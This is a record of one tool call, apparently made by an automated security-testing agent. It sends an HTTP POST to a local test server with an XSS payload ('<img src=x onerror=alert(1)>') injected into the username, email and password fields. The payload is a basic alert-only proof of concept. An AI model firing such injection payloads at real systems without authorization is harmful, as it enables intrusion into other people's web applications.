# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 超时10s","directly_call_identifier":"xss_all_fields_img","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"\u003cimg src=x onerror=alert(1)\u003e","method":"POST","post-params":"username=\u003e\u003cimg src=x onerror=alert(1)\u003e\u0026email=\u003e\u003cimg src=x onerror=alert(1)\u003e\u0026password=\u003e\u003cimg src=x onerror=alert(1)\u003e","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32859/send.php"},"next_movements":[{"id":"xss_content_type_confirm","op":"doing"}],"server_name":""}
```

